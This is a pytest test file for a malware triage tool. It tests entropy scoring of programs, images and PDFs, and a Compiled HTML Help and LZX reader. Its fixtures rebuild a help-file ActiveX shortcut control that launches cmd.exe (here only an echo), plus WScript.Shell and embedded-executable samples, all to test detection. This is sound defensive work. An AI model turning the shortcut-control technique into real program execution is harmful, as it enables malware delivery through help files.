def test_padding_past_the_virtual_size_is_not_named(write):
    report = analyse(write("a.exe", _hidden_pe(bytes(64 * 1024))))
    assert not any(f["key"] == "unmapped_section_data" for f in report.findings)
    text = next(s for s in report.data["pe"]["sections"] if s["name"] == ".text")
    assert text["unmapped_bytes"] >= 60 * 1024


@needs_pefile
def test_quiet_data_past_the_virtual_size_is_named_as_information(write):
    report = analyse(write("a.exe", _hidden_pe(_quiet(64 * 1024))))
    hidden = next(f for f in report.findings if f["key"] == "unmapped_section_data")
    assert hidden["severity"] == "info"


@needs_pefile
def test_a_large_section_alignment_does_not_stretch_what_is_mapped(write):
    """SectionAlignment is the sample's to set; the page is the rounding."""
    pe = bytearray(_hidden_pe(random.Random(4).randbytes(96 * 1024)))
    pe_at = struct.unpack_from("<I", pe, 0x3C)[0]
    struct.pack_into("<I", pe, pe_at + 24 + 32, 0x10000000)
    report = analyse(write("a.exe", bytes(pe)))
    assert any(f["key"] == "unmapped_section_data" and f["severity"] == "low"
               for f in report.findings)


@pytest.mark.parametrize("where", ["rdata", "data"])
def test_a_hot_block_inside_the_standard_sections_is_low(write, where):
    """The shape of 188 of the 283 Program Files programs this finding held
    alone: dense constants compiled into `.rdata`, `.text` or `.data`."""
    report = analyse(write("a.exe", _blob_pe(where)))
    finding = _pe_hotspot(report)
    assert finding["severity"] == "low" and "standard sections" in finding["detail"]
    assert report.data["entropy"]["hot_outside_standard_sections"] == 0


@pytest.mark.parametrize("where", ["overlay", "named"])
def test_a_hot_block_outside_them_is_at_the_gate(write, where):
    report = analyse(write("a.exe", _blob_pe(where)))
    assert _pe_hotspot(report)["severity"] == "medium"
    assert report.data["entropy"]["hot_outside_standard_sections"] > 0


def test_a_long_coff_section_name_is_not_a_standard_one(write):
    assert _pe_hotspot(analyse(write("a.exe", _blob_pe("named", name="/4"))))["severity"] == "medium"


def test_the_signature_does_not_move_a_block_into_a_section(write):
    """A signed program is read the same way: the signature is cut out of
    the scan and the windows still line up with the section table."""
    certificate = build_signature(random.Random(3).randbytes(4096))
    signed = analyse(write("a.exe", _blob_pe("overlay", certificate)))
    assert signed.data["entropy"]["excluded"] is not None
    assert _pe_hotspot(signed)["severity"] == "medium"
    assert _pe_hotspot(analyse(write("b.exe", _blob_pe("rdata", certificate))))["severity"] == "low"


@pytest.mark.parametrize("mode,where,severity", [
    ("medium", "rdata", "medium"), ("low", "overlay", "low"),
    ("location", "rdata", "low"), ("nonsense", "overlay", "medium"),
    ("nonsense", "rdata", "low"),
])
def test_the_mode_decides_in_a_program(write, mode, where, severity):
    config = {**DEFAULT_CONFIG, "entropy_hotspot_pe_mode": mode}
    report = analyse(write("a.exe", _blob_pe(where)), config=config)
    assert _pe_hotspot(report)["severity"] == severity


def test_a_file_that_is_not_a_program_is_scored_as_before(write):
    data = _quiet(150_000) + random.Random(1).randbytes(50_000) + _quiet(150_000)
    report = analyse(write("packed.bin", data), config={**DEFAULT_CONFIG,
                                                        "entropy_hotspot_pe_mode": "low",
                                                        "entropy_hotspot_unknown_mode": "medium"})
    assert _pe_hotspot(report)["severity"] == "medium"
    assert report.data["entropy"]["hot_outside_standard_sections"] is None


def test_a_mode_that_is_not_one_is_reported():
    assert any("entropy_hotspot_pe_mode" in p
               for p in validate_config({**DEFAULT_CONFIG, "entropy_hotspot_pe_mode": "off"}))


# v0.7.15: what still held Program Files after entropy_hotspot.

_DLL = 0x2102


def _no_import_severity(report):
    return next(f["severity"] for f in report.findings if f["key"] == "no_imports")


@needs_pefile
def test_a_dll_with_no_entry_point_and_no_imports_is_low(write):
    """All 20 files `no_imports` held alone on Program Files: signed DLLs
    with code, no entry point, no imports. Nothing in them runs on load."""
    body = build_pe(sections=[(".text", SECTION_CODE, b"\x90" * 0x180)],
                    entry_point=0, characteristics=_DLL)
    report = analyse(write("maths.dll", body))
    assert _no_import_severity(report) == "low"
    assert "nothing in it runs when it is loaded" in next(
        f["detail"] for f in report.findings if f["key"] == "no_imports")


@pytest.mark.parametrize("change", [
    {"entry_point": None},
    {"tls_callbacks": [0x401000]},
    {"characteristics": 0x0102},
])
@needs_pefile
def test_code_that_runs_on_load_keeps_no_imports_at_the_gate(write, change):
    """An entry point, a TLS callback, or an executable rather than a DLL:
    each is code that runs without a host calling it, which is the stub."""
    options = {"entry_point": 0, "characteristics": _DLL, **change}
    if options["entry_point"] is None:
        del options["entry_point"]
    body = build_pe(sections=[(".text", SECTION_CODE, b"\x90" * 0x180)], **options)
    assert _no_import_severity(analyse(write("x.dll", body))) == "medium"


def test_a_google_api_key_is_low_and_other_vendor_keys_stay_medium():
    assert secrets_module.severity_of("google_api_key", secrets_module.KNOWN) == "low"
    assert secrets_module.severity_of("aws_access_key_id", secrets_module.KNOWN) == "medium"
    assert secrets_module.severity_of("github_token", secrets_module.KNOWN) == "medium"


# v0.7.16: Compiled HTML Help. Every help file here is built from harmless
# bytes: the "shortcut" runs `cmd.exe /c echo control`, the program is
# `build_pe()`, and nothing is opened by anything.

import shutil
import subprocess

from maltriage import chm as chm_module
from maltriage import lzx as lzx_module
from maltriage.fixtures import build_chm, lzx_stored

_HHCTRL = ('<OBJECT id=x classid="clsid:adb880a6-d8ff-11cf-9377-00aa003b7a11" width=1 height=1>'
           '<PARAM name="Command" value="{command}"><PARAM name="Button" value="Bitmap::shortcut">'
           '<PARAM name="Item1" value=",{program},/c echo control"><PARAM name="Item2" value="273,1,1">'
           '</OBJECT>')


def _page(text="Hello.", script=False, control=None):
    body = "<html><body><p>" + text + "</p>"
    if control:
        body += _HHCTRL.format(command=control[0], program=control[1])
    if script:
        body += "<script>document.title = 'help';</script>"
    return (body + "</body></html>").encode()


def _chm_keys(report):
    return {f["key"]: f for f in report.findings if f["key"].startswith("chm_")}


def _help(*files, **options):
    return build_chm([("/index.html", _page("Contents."))] + list(files), **options)


def test_a_help_file_is_opened_and_its_pages_are_members(write):
    report = analyse(write("a.chm", _help(("/topics/b.htm", _page("Topic.")))))
    assert report.data["filetype"]["family"] == "chm"
    assert sorted(c.filename for c in report.children) == ["b.htm", "index.html"]
    assert report.data["archive"]["chm"]["pages"] == 2
    assert not _chm_keys(report) and not at_gate(report, "medium")


@pytest.mark.parametrize("compressed", [True, False])
def test_both_sections_are_read(compressed):
    blob = bytes(range(256)) * 300 + b"tail"
    problems = []
    found = chm_module.members(_help(("/data.bin", blob), compressed=compressed), 1 << 24, problems)
    assert {m.name: m.data for m in found}["data.bin"] == blob and problems == []


@pytest.mark.parametrize("reset_frames", [1, 2, 4])
def test_the_compressed_section_is_read_across_resets(reset_frames):
    blob = random.Random(4).randbytes(5 * 32768 + 1234)
    found = chm_module.members(_help(("/big.bin", blob), reset_frames=reset_frames), 1 << 24, [])
    assert {m.name: m.data for m in found}["big.bin"] == blob


def test_an_html_help_control_told_to_run_a_program_is_at_the_gate(write):
    report = analyse(write("a.chm", _help(("/run.htm", _page(control=("ShortCut", "cmd.exe"))))))
    finding = _chm_keys(report)["chm_shortcut_command"]
    assert finding["severity"] == "medium" and "cmd.exe" in finding["detail"]


def test_a_program_the_reader_does_not_know_is_not_named(write):
    report = analyse(write("a.chm", _help(("/run.htm", _page(control=("ShortCut", "C:\\x\\tool.exe"))))))
    finding = _chm_keys(report)["chm_shortcut_command"]
    assert "tool.exe" not in finding["detail"] and finding["severity"] == "medium"


@pytest.mark.parametrize("command", ["WinHelp", "Close", "Related Topics"])
def test_a_control_doing_anything_else_is_not_a_command(write, command):
    report = analyse(write("a.chm", _help(("/run.htm", _page(control=(command, "cmd.exe"))))))
    assert "chm_shortcut_command" not in _chm_keys(report)


def test_a_program_inside_a_help_file_is_at_the_gate(write):
    report = analyse(write("a.chm", _help(("/setup.exe", build_pe()))))
    assert _chm_keys(report)["chm_embedded_program"]["severity"] == "medium"
    assert any(c.data["filetype"]["family"] == "pe" for c in report.children)


def test_a_scripted_page_is_low_and_left_to_the_page(write):
    report = analyse(write("a.chm", _help(("/s.htm", _page(script=True)))))
    keys = _chm_keys(report)
    assert set(keys) == {"chm_scripted_page"} and keys["chm_scripted_page"]["severity"] == "low"


def test_internal_files_are_not_members():
    found = chm_module.members(_help(("/#SYSTEM", b"x" * 10), ("/$OBJINST", b"y" * 10)), 1 << 24, [])
    assert [m.name for m in found] == ["index.html"]


def test_decompression_stops_at_the_limit():
    blob = random.Random(5).randbytes(4 * 32768)
    problems = []
    found = chm_module.members(_help(("/big.bin", blob)), 65536, problems)
    assert any("decompressed the first 65536" in p for p in problems)
    assert len(b"".join(m.data for m in found)) <= 65536


def _stored(blocks, intel=None):
    """An LZX stream of uncompressed blocks of the given contents, no resets."""
    out = bytearray()
    for index, block in enumerate(blocks):
        bits, count = 0, 0
        if index == 0:
            if intel is None:
                bits, count = 0, 1
            else:
                bits, count = (1 << 32) | intel, 33
        bits = (bits << 27) | (3 << 24) | len(block)
        count += 27
        pad = (-count) % 16 or 16
        bits <<= pad
        count += pad
        for shift in range(count - 16, -1, -16):
            out += ((bits >> shift) & 0xFFFF).to_bytes(2, "little")
        out += struct.pack("<III", 1, 1, 1) + block + (b"\x00" if len(block) & 1 else b"")
    return bytes(out)


def test_an_odd_uncompressed_block_is_padded_before_the_next():
    blocks = [b"abcde", b"f" * 32763]
    out, problems = lzx_module.decompress(_stored(blocks), 32768, 16, 0, 1 << 20)
    assert out == b"".join(blocks) and problems == []


def test_calls_are_translated_back_when_the_stream_says_so():
    """The encoder turned each call's relative target into an absolute one;
    reading undoes it inside the translation size and leaves the rest."""
    def call(value):
        return b"\xe8" + value.to_bytes(4, "little", signed=True)

    frame = b"\x90" * 10 + call(100) + call(-5) + call(5000) + b"\x90" * 20
    out, _ = lzx_module.decompress(_stored([frame]), len(frame), 16, 0, 1 << 20)
    assert out == frame
    back, _ = lzx_module.decompress(_stored([frame], intel=1000), len(frame), 16, 0, 1 << 20)
    assert int.from_bytes(back[11:15], "little", signed=True) == 100 - 10
    assert int.from_bytes(back[16:20], "little", signed=True) == -5 + 1000
    assert int.from_bytes(back[21:25], "little", signed=True) == 5000


class _LzxWriter:
    """A small LZX encoder for the tests: flat main and length trees (every
    main symbol nine bits, every length eight), an aligned tree that is not
    flat (so its codes are not the bits they stand for), and tokens chosen
    by the test. It writes what the format allows, not what a compressor would
    choose, so each path of the decoder can be reached on purpose."""

    MAIN = 256 + 32 * 8           # a 64 KiB window: 32 position slots
    ALIGNED = [1, 2, 3, 4, 5, 6, 7, 7]
    ALIGNED_CODES = [(0b0, 1), (0b10, 2), (0b110, 3), (0b1110, 4), (0b11110, 5),
                     (0b111110, 6), (0b1111110, 7), (0b1111111, 7)]

    def __init__(self):
        self.words = bytearray()
        self.acc = 0
        self.count = 0
        self.intel_done = False

    def bits(self, value, n):
        self.acc = (self.acc << n) | (value & ((1 << n) - 1))
        self.count += n
        while self.count >= 16:
            self.count -= 16
            self.words += ((self.acc >> self.count) & 0xFFFF).to_bytes(2, "little")
        self.acc &= (1 << self.count) - 1

    def _lengths(self, n, length):
        for _ in range(20):
            self.bits(5, 4)
        for _ in range(n):
            self.bits((0 - length) % 17, 5)

    def header(self):
        if not self.intel_done:
            self.bits(0, 1)
            self.intel_done = True

    def block(self, tokens, aligned=False):
        self.header()
        size = sum(1 if isinstance(t, int) else t[0] for t in tokens)
        self.bits(2 if aligned else 1, 3)
        self.bits(size >> 8, 16)
        self.bits(size & 0xFF, 8)
        if aligned:
            for length in self.ALIGNED:
                self.bits(length, 3)
        self._lengths(256, 9)
        self._lengths(self.MAIN - 256, 9)
        self._lengths(249, 8)
        for token in tokens:
            if isinstance(token, int):
                self.bits(token, 9)
                continue
            length, slot, footer = token
            header = min(length - 2, 7)
            self.bits(256 + slot * 8 + header, 9)
            if header == 7:
                self.bits(length - 9, 8)
            if slot < 3:
                continue
            extra = lzx_module._EXTRA[slot]
            if aligned and extra >= 3:
                self.bits(footer >> 3, extra - 3)
                self.bits(*self.ALIGNED_CODES[footer & 7])
            else:
                self.bits(footer, extra)

    def stored(self, data):
        self.header()
        self.bits(3, 3)
        self.bits(len(data) >> 8, 16)
        self.bits(len(data) & 0xFF, 8)
        self.bits(0, (-self.count) % 16 or 16)
        self.words += struct.pack("<III", 1, 1, 1) + data + (b"\x00" if len(data) & 1 else b"")

    def done(self):
        if self.count:
            self.bits(0, 16 - self.count)
        return bytes(self.words)


def _lzx_match(offset):
    """The slot and footer that encode a match `offset` bytes back."""
    formatted = offset + 2
    slot = max(s for s in range(3, 32) if lzx_module._BASE[s] <= formatted)
    return slot, formatted - lzx_module._BASE[slot]


@pytest.mark.parametrize("aligned", [False, True])
def test_matches_decode_in_verbatim_and_aligned_blocks(aligned):
    text = b"the quick brown fox jumps over the lazy dog. "
    tokens = list(text)
    tokens.append((len(text), *_lzx_match(len(text))))              # repeat the sentence
    tokens.append((20, *_lzx_match(13)))                            # an overlapping copy
    tokens.append((5, 0, 0))                                    # repeat offset R0
    tokens.append((257, *_lzx_match(len(text) * 2 + 20)))           # the longest match
    writer = _LzxWriter()
    writer.block(tokens, aligned=aligned)
    stream = writer.done()
    expected = bytearray(text)
    for length, offset in ((len(text), len(text)), (20, 13), (5, 13), (257, len(text) * 2 + 20)):
        for _ in range(length):
            expected.append(expected[-offset])
    out, problems = lzx_module.decompress(stream, len(expected), 16, 0, 1 << 20)
    assert problems == [] and out == bytes(expected)


def test_a_stored_block_after_a_compressed_one_starting_on_a_word_boundary():
    """The format reads one to sixteen bits of padding before stored data,
    never none: when the header ends exactly on a word, a whole word is
    padding. Literal counts are chosen until the header lands there."""
    for literals in range(1, 40):
        writer = _LzxWriter()
        writer.block([ord("a")] * literals)
        if (writer.count + 27) % 16 == 0:
            break
    assert (writer.count + 27) % 16 == 0
    writer.stored(b"STORED")
    stream = writer.done()
    out, problems = lzx_module.decompress(stream, literals + 6, 16, 0, 1 << 20)
    assert problems == [] and out == b"a" * literals + b"STORED"


@pytest.mark.parametrize("bits", [14, 22])
def test_a_window_lzx_does_not_have_is_refused(bits):
    with pytest.raises(lzx_module.LzxError):
        lzx_module.decompress(b"", 10, bits, 0, 100)


def test_a_stream_that_ends_early_says_so():
    stream = _stored([b"x" * 1000])[:200]
    out, problems = lzx_module.decompress(stream, 1000, 16, 0, 1 << 20)
    assert problems and len(out) < 1000


def test_every_truncation_and_mutation_of_a_help_file_is_read_without_raising():
    whole = _help(("/a.htm", _page(script=True, control=("ShortCut", "cmd.exe"))),
                  ("/b.bin", random.Random(6).randbytes(40000)))
    rng = random.Random(7)
    started = time.perf_counter()
    for end in range(0, len(whole), 911):
        try:
            chm_module.members(whole[:end], 1 << 20, [])
        except chm_module.ChmError:
            pass
    for _ in range(600):
        data = bytearray(whole)
        for _ in range(rng.randint(1, 8)):
            data[rng.randrange(len(data))] = rng.randrange(256)
        try:
            for member in chm_module.members(bytes(data), 1 << 20, []):
                chm_module.shortcut_commands(member.data)
        except chm_module.ChmError:
            pass
    assert time.perf_counter() - started < 60


def test_random_bytes_as_lzx_stop_with_a_reason_and_in_bounded_time():
    rng = random.Random(8)
    started = time.perf_counter()
    for _ in range(300):
        out, problems = lzx_module.decompress(rng.randbytes(rng.randrange(1, 4000)), 65536,
                                              16, 2, 1 << 20)
        assert len(out) <= 65536
    assert time.perf_counter() - started < 60


def test_a_directory_entry_that_runs_off_its_chunk_is_said():
    data = bytearray(_help())
    at = data.index(b"PMGL")
    struct.pack_into("<I", data, at + 4, 0)          # no free space: entries run to the end
    problems = []
    chm_module.directory(bytes(data), problems)
    assert problems


def test_not_a_help_file_is_refused():
    with pytest.raises(chm_module.ChmError):
        chm_module.members(b"ITSF" + b"\x00" * 200, 1 << 20, [])


@pytest.mark.skipif(not (shutil.which("chmcmd") and shutil.which("extract_chmLib")),
                    reason="needs chmcmd (Free Pascal) and chmlib's extract_chmLib")
def test_the_reader_agrees_with_chmlib_on_files_chmcmd_compiles(tmp_path):
    """chmcmd compresses with LZX verbatim blocks; chmlib is an independent
    decoder. Every file, byte for byte."""
    project = tmp_path / "p"
    project.mkdir()
    rng = random.Random(9)
    words = ["alpha", "beta", "gamma", "help", "topic", "index", "page", "file"]
    contents = {
        "index.html": _page(" ".join(rng.choice(words) for _ in range(60000))),
        "run.htm": _page(control=("ShortCut", "cmd.exe")),
        "noise.bin": rng.randbytes(70000),
        "a.js": b"var x = 1;\n" * 3000,
    }
    for name, blob in contents.items():
        (project / name).write_bytes(blob)
    (project / "t.hhp").write_text("[OPTIONS]\nCompiled file=t.chm\nDefault topic=index.html\n\n"
                                   "[FILES]\n" + "\n".join(contents) + "\n",
                                   encoding="utf-8")
    subprocess.run(["chmcmd", "t.hhp"], cwd=project, capture_output=True, check=True)
    reference = tmp_path / "ref"
    reference.mkdir()
    subprocess.run(["extract_chmLib", str(project / "t.chm"), str(reference)], capture_output=True)
    problems = []
    found = {m.name: m.data for m in chm_module.members((project / "t.chm").read_bytes(), 1 << 26,
                                                         problems)}
    assert problems == []
    for name, blob in contents.items():
        assert found[name] == blob == (reference / name).read_bytes(), name


@pytest.mark.skipif(not shutil.which("extract_chmLib"), reason="needs chmlib's extract_chmLib")
def test_chmlib_reads_the_fixture_as_the_reader_does(tmp_path):
    """The fixture writer is checked against an independent reader too."""
    blob = random.Random(10).randbytes(3 * 32768 + 77)
    path = tmp_path / "f.chm"
    path.write_bytes(_help(("/big.bin", blob)))
    reference = tmp_path / "ref"
    reference.mkdir()
    subprocess.run(["extract_chmLib", str(path), str(reference)], capture_output=True)
    assert (reference / "big.bin").read_bytes() == blob


# v0.7.17: an image's own compressed data is the image's.

from maltriage import images as images_module
from maltriage.fixtures import build_gif, build_jpeg, build_png


def _hot_image(family, payload=None):
    """The shape that held 38 of 94 help files: a quiet header or palette,
    a few hundred bytes of compressed image data, and nothing else."""
    noise = random.Random(11).randbytes(700) if payload is None else payload
    return {"gif": lambda: build_gif(noise),
            "png": lambda: build_png(noise, text=b"\x00" * 800),
            "jpeg": lambda: build_jpeg(noise, comment=b"\x00" * 800)}[family]()


def _image_hotspot(report):
    return next((f for f in report.findings if f["key"] == "entropy_hotspot"), None)


@pytest.mark.parametrize("family", ["gif", "png", "jpeg"])
def test_an_images_compressed_data_is_the_image(write, family):
    report = analyse(write(f"a.{family}", _hot_image(family)))
    finding = _image_hotspot(report)
    assert finding["severity"] == "low" and "the image data" in finding["detail"]
    assert report.data["entropy"]["hot_outside_format_regions"] == 0


@pytest.mark.parametrize("family", ["gif", "png", "jpeg"])
def test_bytes_appended_after_the_image_still_count(write, family):
    appended = _hot_image(family) + b"\x00" * 4000 + random.Random(12).randbytes(3000) + b"\x00" * 4000
    report = analyse(write(f"a.{family}", appended))
    assert _image_hotspot(report)["severity"] == "medium"
    assert report.data["entropy"]["hot_outside_format_regions"] > 0


@pytest.mark.parametrize("family", ["gif", "png", "jpeg"])
def test_an_image_whose_structure_does_not_hold_is_scored_as_before(write, family):
    whole = _hot_image(family)
    cut = whole[:-1] if family != "png" else whole[:-14]
    report = analyse(write(f"a.{family}", cut))
    assert report.data["entropy"]["hot_outside_format_regions"] is None
    assert _image_hotspot(report)["severity"] == "medium"


def test_an_image_larger_than_the_walk_limit_is_scored_as_before(write):
    path = write("a.gif", _hot_image("gif"))
    report = analyse(path, config={**DEFAULT_CONFIG, "image_max_walk_bytes": 1000})
    assert _image_hotspot(report)["severity"] == "medium"


def test_the_walkers_find_the_end_and_nothing_past_it(tmp_path):
    cases = {"gif": build_gif(b"\x01" * 600), "png": build_png(b"\x02" * 600),
             "jpeg": build_jpeg(bytes(range(256)) * 3, restart_every=100)}
    for family, data in cases.items():
        path = tmp_path / family
        path.write_bytes(data + b"\xff\xd9GIF89a;IEND" * 3)
        assert images_module.end(path, family, len(data) + 36, 1 << 20) == len(data), family


def test_a_png_that_does_not_start_with_its_header_is_not_walked(tmp_path):
    data = bytearray(build_png(b"\x00" * 10))
    data[12:16] = b"IDAT"
    path = tmp_path / "a.png"
    path.write_bytes(bytes(data))
    assert images_module.end(path, "png", len(data), 1 << 20) is None


def test_a_gif_with_a_block_it_does_not_know_is_not_walked(tmp_path):
    data = build_gif(b"\x00" * 10, trailer=False) + b"\x99"
    path = tmp_path / "a.gif"
    path.write_bytes(data)
    assert images_module.end(path, "gif", len(data), 1 << 20) is None


def test_every_truncation_and_mutation_of_an_image_is_walked_without_raising(tmp_path):
    rng = random.Random(13)
    path = tmp_path / "x"
    for family in ("gif", "png", "jpeg"):
        whole = _hot_image(family)
        for end in range(0, len(whole), 37):
            path.write_bytes(whole[:end])
            images_module.end(path, family, end, 1 << 20)
        for _ in range(300):
            data = bytearray(whole)
            for _ in range(rng.randint(1, 6)):
                data[rng.randrange(len(data))] = rng.randrange(256)
            path.write_bytes(bytes(data))
            found = images_module.end(path, family, len(data), 1 << 20)
            assert found is None or 0 < found <= len(data)


def test_the_walkers_agree_with_pillow_on_real_images(tmp_path):
    """Pillow, where it is installed, writes each format for real: a
    baseline and a progressive JPEG, an animated GIF, a PNG."""
    pil = pytest.importorskip("PIL.Image")
    rng = random.Random(14)
    picture = pil.new("RGB", (80, 50), (255, 255, 255))
    pixels = picture.load()
    for _ in range(1500):
        pixels[rng.randrange(80), rng.randrange(50)] = (rng.randrange(256), rng.randrange(256), 0)
    for family, fmt, options in (("png", "PNG", {}), ("gif", "GIF", {}),
                                 ("gif", "GIF", {"save_all": True,
                                                 "append_images": [picture.rotate(90)]}),
                                 ("jpeg", "JPEG", {"quality": 80}),
                                 ("jpeg", "JPEG", {"progressive": True})):
        buffer = io.BytesIO()
        picture.save(buffer, fmt, **options)
        data = buffer.getvalue()
        path = tmp_path / f"p.{family}"
        path.write_bytes(data + b"appended")
        assert images_module.end(path, family, len(data) + 8, 1 << 26) == len(data), (fmt, options)


# v0.7.18: a hot window in binary data of no known format.

def _unknown_blob(head=b"\x00" * 4096):
    return head + b"\x00" * 36000 + random.Random(15).randbytes(20000) + b"\x00" * 40000


def test_a_hot_window_in_unidentified_binary_data_is_low(write):
    """On Program Files the last files this held were audio, instrument
    presets and resource packs; the same file all random was always low."""
    report = analyse(write("a.nkp", _unknown_blob()))
    finding = _hotspot(report)[0]
    assert finding["severity"] == "low" and "no format this tool knows" in finding["detail"]
    assert report.data["entropy"]["family"] == "unknown"
    assert report.data["entropy"]["reads_as_text"] is False


def test_a_binary_block_in_a_text_file_stays_at_the_gate(write):
    text = b"Set shell = CreateObject(\"WScript.Shell\")\r\n" * 120
    report = analyse(write("a.vbs", _unknown_blob(head=text)))
    assert report.data["entropy"]["reads_as_text"] is True
    assert _hotspot(report)[0]["severity"] == "medium"


def test_the_earlier_rule_is_a_setting(write):
    report = analyse(write("a.bin", _unknown_blob()),
                     config={**DEFAULT_CONFIG, "entropy_hotspot_unknown_mode": "medium"})
    assert _hotspot(report)[0]["severity"] == "medium"


def test_an_identified_format_is_not_affected(write):
    """A GIF with data appended past its end is still the appended shape."""
    data = build_gif(random.Random(16).randbytes(700)) + b"\x00" * 4000 + \
        random.Random(17).randbytes(3000) + b"\x00" * 4000
    report = analyse(write("a.gif", data))
    assert _hotspot(report)[0]["severity"] == "medium"


def test_an_unknown_mode_that_is_not_one_is_reported():
    assert any("entropy_hotspot_unknown_mode" in p
               for p in validate_config({**DEFAULT_CONFIG, "entropy_hotspot_unknown_mode": "off"}))


# v0.7.19: a PDF's streams are the PDF's; an attachment is not.

from maltriage import pdf as pdf_module
from maltriage.fixtures import build_pdf

_PDF_TEXT = (b"", b"BT /F1 12 Tf 72 720 Td (Hello, this is page text.) Tj ET\n" * 600)


def _deflated(data):
    """Bytes that inflate: what a FlateDecode stream holds. Random bytes go
    through zlib in stored blocks and stay as hot as they were."""
    return zlib.compress(data, 9)


def _pdf_with(entries=b"/Filter /FlateDecode", appended=b"", catalog_extra=b"", data=None):
    """Quiet page text, and one stream of compressed bytes."""
    data = _deflated(random.Random(18).randbytes(24000)) if data is None else data
    return build_pdf([_PDF_TEXT, (entries, data)], appended=appended, catalog_extra=catalog_extra)


def _pdf_hotspot(report):
    return next((f for f in report.findings if f["key"] == "entropy_hotspot"), None)


def test_a_pdfs_compressed_stream_is_the_pdfs(write):
    """15 of 161 PDFs on the documents corpus were held for this alone."""
    report = analyse(write("a.pdf", _pdf_with()))
    finding = _pdf_hotspot(report)
    assert finding["severity"] == "low" and "a PDF stream" in finding["detail"]
    assert report.data["entropy"]["hot_outside_format_regions"] == 0


def test_bytes_appended_after_a_pdf_still_count(write):
    appended = b"\x00" * 30000 + random.Random(19).randbytes(20000) + b"\x00" * 30000
    report = analyse(write("a.pdf", _pdf_with(data=b"q 1 0 0 1 0 0 cm Q\n" * 1000, appended=appended)))
    assert _pdf_hotspot(report)["severity"] == "medium"


def test_an_embedded_file_is_not_the_pdfs(write):
    report = analyse(write("a.pdf", _pdf_with(entries=b"/Type /EmbeddedFile /Filter /FlateDecode")))
    assert _pdf_hotspot(report)["severity"] == "medium"
    finding = next(f for f in report.findings if f["key"] == "pdf_embedded_file")
    assert finding["severity"] == "low" and finding["evidence"][0]["value"] == 1


def test_an_embedded_file_named_only_by_a_file_specification_is_found():
    """`/Type` is optional on an embedded file stream; the `/EF` entry that
    names it is not."""
    data = _pdf_with(entries=b"/Filter /FlateDecode",
                     catalog_extra=b"/Names << /EmbeddedFiles << /Names [(x.exe) "
                                   b"<< /Type /Filespec /F (x.exe) /EF << /F 4 0 R >> >> ] >> >>")
    found = pdf_module.streams(data)
    assert [s.embedded for s in found] == [False, True]


def test_a_stream_is_exactly_its_data():
    data = build_pdf([(b"", b"first"), (b"/Filter /X", b"second"), (b"", b"")])
    found = pdf_module.streams(data)
    assert [data[s.start:s.end] for s in found] == [b"first", b"second", b""]


def test_bytes_that_do_not_decode_as_their_filter_are_not_a_region(write):
    """v0.7.21: saying `/FlateDecode` does not make random bytes the PDF's."""
    hot = random.Random(20).randbytes(24000)
    report = analyse(write("a.pdf", _pdf_with(data=hot)))
    assert _pdf_hotspot(report)["severity"] == "medium"
    assert report.data["filetype"]["pdf_streams"]["regions"] == 0


def test_a_file_that_is_not_a_pdf_has_no_streams():
    assert pdf_module.streams(b"%!PS-Adobe-3.0\n>> stream\nx\nendstream") is None


def test_a_pdf_larger_than_the_walk_limit_is_scored_as_before(write):
    report = analyse(write("a.pdf", _pdf_with()), config={**DEFAULT_CONFIG, "pdf_max_walk_bytes": 1000})
    assert _pdf_hotspot(report)["severity"] == "medium"


def test_every_truncation_and_mutation_of_a_pdf_is_read_without_raising():
    whole = _pdf_with(entries=b"/Type /EmbeddedFile")
    rng = random.Random(21)
    for end in range(0, len(whole), 997):
        for s in pdf_module.streams(whole[:end]) or []:
            assert 0 <= s.start <= s.end <= end
    for _ in range(200):
        data = bytearray(whole)
        for _ in range(rng.randint(1, 8)):
            data[rng.randrange(len(data))] = rng.choice(b"<>/ \nstream0123456789")
        for s in pdf_module.streams(bytes(data)) or []:
            assert 0 <= s.start <= s.end <= len(data)


def test_the_streams_agree_with_qpdf(tmp_path):
    """pikepdf (qpdf), where it is installed, writes a page, a picture and an
    attachment, with and without object streams; every stream's bytes are
    the ones qpdf reads as its raw data, and the attachment is the one
    left out."""
    pikepdf = pytest.importorskip("pikepdf")
    rng = random.Random(22)
    document = pikepdf.new()
    document.add_blank_page()
    page = document.pages[0]
    picture = pikepdf.Stream(document, rng.randbytes(9000))
    picture.Type, picture.Subtype = pikepdf.Name.XObject, pikepdf.Name.Image
    picture.Width, picture.Height, picture.BitsPerComponent = 50, 60, 8
    picture.ColorSpace = pikepdf.Name.DeviceRGB
    page.Resources = pikepdf.Dictionary(XObject=pikepdf.Dictionary(Im0=picture))
    page.Contents = pikepdf.Stream(document, b"q 50 0 0 60 0 0 cm /Im0 Do Q\n" * 50)
    document.attachments["tool.exe"] = pikepdf.AttachedFileSpec(document, b"MZ" + rng.randbytes(4000))
    for mode in (pikepdf.ObjectStreamMode.disable, pikepdf.ObjectStreamMode.generate):
        buffer = io.BytesIO()
        document.save(buffer, object_stream_mode=mode, compress_streams=False)
        data = buffer.getvalue()
        found = pdf_module.streams(data)
        raws, embedded = [], 0
        reread = pikepdf.open(io.BytesIO(data))  # binary API
        for obj in reread.objects:
            if isinstance(obj, pikepdf.Stream):
                raws.append(bytes(obj.read_raw_bytes()))
                embedded += obj.get("/Type") == "/EmbeddedFile"
        assert sorted(data[s.start:s.end] for s in found) == sorted(raws)
        assert sum(s.embedded for s in found) == embedded == 1


def test_a_hot_window_in_a_zip_container_is_its_members(write):
    """An Office document stores its XML and deflates the rest; the
    container said again, at medium, what a member says for itself."""
    path = write("a.docx", b"")
    with zipfile.ZipFile(path, "w") as archive:
        archive.writestr("[Content_Types].xml", "<Types/>" * 20000, compress_type=zipfile.ZIP_STORED)
        archive.writestr("word/document.xml", "<w:p>hello</w:p>" * 20000,
                         compress_type=zipfile.ZIP_STORED)
        archive.writestr("word/media/image1.bin", random.Random(23).randbytes(30000),
                         compress_type=zipfile.ZIP_STORED)
    report = analyse(path)
    assert _pdf_hotspot(report)["severity"] == "low"
    assert "members are analysed" in _pdf_hotspot(report)["detail"]


@pytest.mark.parametrize("region_end,outside", [(24576 - 400, 0), (24576 - 2048, 1)])
def test_a_window_may_cross_a_regions_edge_by_a_sixteenth(region_end, outside):
    """A few bytes of a PDF's dictionary beside its stream are an edge; a
    quarter of a window outside every region is data of its own."""
    data = b"\x00" * 16384 + random.Random(24).randbytes(8192) + b"\x00" * 40960
    extractor = EntropyExtractor()
    ctx = {"size": len(data), "format_regions": [(0, region_end)]}
    extractor.begin(Path("x"), ctx, DEFAULT_CONFIG)
    extractor.feed(data)
    result = extractor.finish(Path("x"), ctx, DEFAULT_CONFIG)
    assert result["window_size"] == 8192 and result["high_entropy_windows"] == 1
    assert result["hot_outside_format_regions"] == outside


# v0.7.20: the bytes between regions are judged on their own.

